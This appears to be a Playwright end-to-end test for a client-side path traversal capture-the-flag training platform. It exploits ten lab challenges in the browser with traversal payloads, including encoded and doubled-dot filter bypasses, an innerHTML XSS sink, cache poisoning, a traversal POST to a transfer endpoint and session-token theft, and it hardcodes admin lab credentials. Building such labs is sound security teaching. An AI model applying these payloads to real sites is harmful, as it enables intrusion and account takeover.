'use strict';
// End-to-end BROWSER test (Playwright + system Chromium) against the live server.
// For each flag we exploit via the INTENDED client-side path traversal, executed inside
// the real browser page context (so the browser's own URL normalization applies to the
// fetch the same way it would for a real attacker), then submit the captured flag
// through the SPA's UI and assert scoring / writeup unlock / leaderboard / persistence.

const { chromium } = require('playwright');
const BASE = process.env.BASE || 'http://localhost:3000';
const CHROME = '/opt/pw-browsers/chromium-1194/chrome-linux/chrome';

let pass = 0, fail = 0;
const ok = (n, c, x) => { if (c) { pass++; console.log('  PASS', n); } else { fail++; console.log('  FAIL', n, x !== undefined ? JSON.stringify(x).slice(0, 240) : ''); } };

// Each entry: [challengeId, async (page) => capturedFlagString]
// The exploit functions run real fetch() calls from the browser page (page.evaluate),
// using the intended traversal payloads. Browser normalization of ../ is in effect.
const EXPLOITS = {
  // Helpdesk: basic ../ in the ticket id
  'hd-1': (page) => page.evaluate(async () => {
    const r = await fetch('/api/helpdesk/tickets/../config/internal');
    return (await r.json()).flag;
  }),
  // Helpdesk: encoded traversal slips the literal-"../" blocklist on the search loader
  'hd-2': (page) => page.evaluate(async () => {
    const r = await fetch('/api/helpdesk/search/..%2f..%2faudit%2fsecret');
    return (await r.json()).flag;
  }),
  // Helpdesk: ....// survives the single-pass strip on the notes loader
  'hd-3': (page) => page.evaluate(async () => {
    const r = await fetch('/api/helpdesk/notes/....//....//admin//notes');
    return (await r.json()).flag;
  }),
  // ShopFront: reviews -> internal orders (IDOR)
  'sf-1': (page) => page.evaluate(async () => {
    const r = await fetch('/api/shop/reviews/../internal/orders/1001');
    return (await r.json()).flag;
  }),
  // ShopFront: reviews -> internal draft preview whose body feeds an innerHTML sink.
  // We exercise the genuine sink: write the fetched body into the DOM and let the
  // onerror handler fire, exactly as the vulnerable widget would.
  'sf-2': (page) => page.evaluate(async () => {
    return await new Promise(async (resolve) => {
      window.__cspt_xss = (f) => resolve(f);          // the sink the payload calls
      const r = await fetch('/api/shop/reviews/../internal/draft/preview');
      const data = await r.json();
      const host = document.createElement('div');
      document.body.appendChild(host);
      host.innerHTML = data.body;                      // DOM XSS sink reached via CSPT
      setTimeout(() => resolve(null), 2000);
    });
  }),
  // ShopFront: avatar proxy -> internal session rotate (ATO); token is the flag
  'sf-3': (page) => page.evaluate(async () => {
    const r = await fetch('/api/shop/avatar/proxy/../../internal/session/rotate/1001');
    return (await r.json()).token;
  }),
  // MetricsHub: widget -> internal metadata (SSRF)
  'mh-1': (page) => page.evaluate(async () => {
    const r = await fetch('/api/metrics/widget/../internal/metadata/latest');
    return (await r.json()).flag;
  }),
  // CDN Edge: poison cache (traversed path + public ?key), then read public asset.
  // The browser collapses the ../ in the path; the ?key query survives -> poisoning.
  'cdn-1': (page) => page.evaluate(async () => {
    await fetch('/api/cache/asset/public/banner/../../private/report?key=banner'); // poison
    const r = await fetch('/api/cache/asset/public/banner?key=banner');            // read poisoned
    return (await r.json()).body.flag;
  }),
  // BankPortal: POST traversal profile -> internal transfer confirm (CSRF)
  'bp-1': (page) => page.evaluate(async () => {
    const r = await fetch('/api/bank/profile/../internal/transfer/confirm', { method: 'POST' });
    return (await r.json()).flag;
  }),
  // Gateway: two-stage — discover services registry, then traverse to vault
  'gw-1': (page) => page.evaluate(async () => {
    const reg = await fetch('/api/gw/route/../internal/services');
    const services = (await reg.json()).services;            // stage 1: discovery
    const vault = services.find((s) => s.name === 'vault');
    const r = await fetch('/api/gw/route/../internal/services/vault'); // stage 2: pivot
    return (await r.json()).flag;
  }),
};

// Solve order respects tier gating: all Easy, then Medium, then Hard.
const ORDER = ['hd-1', 'hd-2', 'hd-3', 'sf-1', 'sf-2', 'mh-1', 'gw-1', 'sf-3', 'cdn-1', 'bp-1'];

(async () => {
  const browser = await chromium.launch({ executablePath: CHROME, args: ['--no-sandbox'] });
  const ctx = await browser.newContext();
  const page = await ctx.newPage();
  const username = 'pw_' + Date.now();

  page.on('pageerror', (e) => { fail++; console.log('  FAIL page JS error:', e.message); });

  console.log('\n[Browser] load + register through the UI');
  await page.goto(BASE + '/', { waitUntil: 'networkidle' });
  // Boot animation may be showing; the SPA removes #boot then renders the auth view.
  await page.waitForTimeout(800);
  // Force straight to login view (skip boot wait variability)
  await page.evaluate(() => { sessionStorage.setItem('cspt_booted', '1'); });
  await page.goto(BASE + '/#/login', { waitUntil: 'domcontentloaded' });
  await page.waitForSelector('#tab-reg', { timeout: 8000 });
  await page.click('#tab-reg');
  await page.fill('#au-user', username);
  await page.fill('#au-pass', 'pass1234');
  await page.click('#au-submit');
  // After register the SPA routes to home and shows the topbar
  await page.waitForSelector('.topbar:not(.hidden)', { timeout: 8000 });
  ok('registration logs in (topbar visible)', true);
  const navText = await page.textContent('#nav');
  ok('nav shows Console/Challenges/Leaderboard/Profile', /Console/.test(navText) && /Challenges/.test(navText), navText);

  console.log('\n[Browser] capture + submit each flag through its intended CSPT path');
  const captured = {};
  for (const id of ORDER) {
    const flag = await EXPLOITS[id](page);
    ok(`exploit ${id} captured a flag in-browser`, typeof flag === 'string' && flag.startsWith('CSPT{'), { flag });
    captured[id] = flag;

    // Submit through the SPA UI: navigate to the challenge page, type the flag, click submit.
    await page.goto(BASE + '/#/challenge/' + id, { waitUntil: 'domcontentloaded' });
    await page.waitForSelector('#flag-input', { timeout: 8000 });
    await page.fill('#flag-input', flag);
    await page.click('#flag-submit');
    // Success -> the detail re-renders with a "solved" badge in the meta bar.
    await page.waitForFunction(() => {
      const meta = document.querySelector('.cd-meta');
      return meta && /solved/i.test(meta.textContent);
    }, { timeout: 8000 }).catch(() => {});
    const solvedBadge = await page.$('.cd-meta .badge.solved');
    ok(`submit ${id} via UI marks solved`, !!solvedBadge);
    // And the player UI must NOT contain a writeup or hint anywhere.
    const leak = await page.evaluate(() => {
      const t = document.body.textContent || '';
      return { hasWriteup: !!document.querySelector('.writeup'), hasHint: !!document.querySelector('.hint, .hint-unlock') };
    });
    ok(`no writeup/hint leaked to player on ${id}`, !leak.hasWriteup && !leak.hasHint, leak);
  }

  console.log('\n[Browser] challenge brief stays minimal (no vuln class / payload leak)');
  await page.goto(BASE + '/#/challenge/sf-1', { waitUntil: 'domcontentloaded' });
  await page.waitForSelector('.cd-meta', { timeout: 8000 });
  const briefText = (await page.textContent('#app')).toLowerCase();
  ok('brief does not say "path traversal"', !briefText.includes('path traversal'), { snippet: briefText.slice(0, 80) });
  ok('brief does not say "cspt"', !briefText.includes('cspt'), { snippet: briefText.slice(0, 80) });
  ok('solved challenge shows no writeup panel', !(await page.$('.writeup')));

  console.log('\n[Browser] profile reflects full completion + scoring');
  await page.goto(BASE + '/#/profile', { waitUntil: 'domcontentloaded' });
  await page.waitForSelector('.stats', { timeout: 8000 });
  const statsText = await page.textContent('.stats');
  ok('profile shows 10/10 flags', /10\/10/.test(statsText), statsText);
  ok('profile shows 100% completion', /100%/.test(statsText), statsText);
  ok('profile shows total score 2600', /2600/.test(statsText), statsText);

  console.log('\n[Browser] leaderboard updates with this operator');
  await page.goto(BASE + '/#/leaderboard', { waitUntil: 'domcontentloaded' });
  await page.waitForSelector('table', { timeout: 8000 });
  const lbText = await page.textContent('#lb-table');
  ok('leaderboard lists operator', lbText.includes(username), { sample: lbText.slice(0, 120) });
  ok('leaderboard shows score 2600 for operator', /2600/.test(lbText), { sample: lbText.slice(0, 200) });

  console.log('\n[Browser] persistence: reload from scratch keeps solves (DB-backed)');
  const ctx2 = await browser.newContext();          // fresh cookies
  const page2 = await ctx2.newPage();
  await page2.goto(BASE + '/#/login', { waitUntil: 'domcontentloaded' });
  await page2.evaluate(() => sessionStorage.setItem('cspt_booted', '1'));
  await page2.goto(BASE + '/#/login', { waitUntil: 'domcontentloaded' });
  await page2.waitForSelector('#au-user', { timeout: 8000 });
  await page2.fill('#au-user', username);
  await page2.fill('#au-pass', 'pass1234');
  await page2.click('#au-submit');
  await page2.waitForSelector('.topbar:not(.hidden)', { timeout: 8000 });
  await page2.goto(BASE + '/#/profile', { waitUntil: 'domcontentloaded' });
  await page2.waitForSelector('.stats .v', { timeout: 8000 });
  await page2.waitForFunction(() => {
    const el = document.querySelector('.stats');
    return el && /%/.test(el.textContent) && !/loading/i.test(el.textContent);
  }, { timeout: 8000 }).catch(() => {});
  await page2.waitForTimeout(400);
  const stats2 = await page2.textContent('.stats');
  ok('re-login shows persisted 100% completion', /100%/.test(stats2), stats2);

  // distinct flags sanity
  const uniq = new Set(Object.values(captured));
  ok('all 10 captured flags are distinct', uniq.size === 10, { count: uniq.size });

  console.log('\n[Browser] admin can read private writeups in the dashboard');
  const actx = await browser.newContext();
  const apage = await actx.newPage();
  await apage.goto(BASE + '/#/login', { waitUntil: 'domcontentloaded' });
  await apage.evaluate(() => sessionStorage.setItem('cspt_booted', '1'));
  await apage.goto(BASE + '/#/login', { waitUntil: 'domcontentloaded' });
  await apage.waitForSelector('#au-user', { timeout: 8000 });
  await apage.fill('#au-user', 'admin');
  await apage.fill('#au-pass', 'admin12345');
  await apage.click('#au-submit');
  await apage.waitForSelector('.topbar:not(.hidden)', { timeout: 8000 });
  await apage.goto(BASE + '/#/admin', { waitUntil: 'domcontentloaded' });
  await apage.waitForSelector('#ad-writeups', { timeout: 8000 });
  await apage.waitForFunction(() => {
    const el = document.querySelector('#ad-writeups');
    return el && /solution|mitigation/i.test(el.textContent);
  }, { timeout: 8000 }).catch(() => {});
  const adminWriteupText = await apage.textContent('#ad-writeups');
  ok('admin dashboard renders private writeups', /mitigation/i.test(adminWriteupText) && /references/i.test(adminWriteupText), { sample: adminWriteupText.slice(0, 100) });
  ok('admin writeups include real references (Doyensec/PortSwigger/CVE)',
     /doyensec|portswigger|cve-/i.test(adminWriteupText));

  await browser.close();
  console.log(`\nRESULT: ${pass} passed, ${fail} failed`);
  process.exit(fail ? 1 : 0);
})().catch((e) => { console.log('HARNESS ERROR', e.stack || e); process.exit(2); });
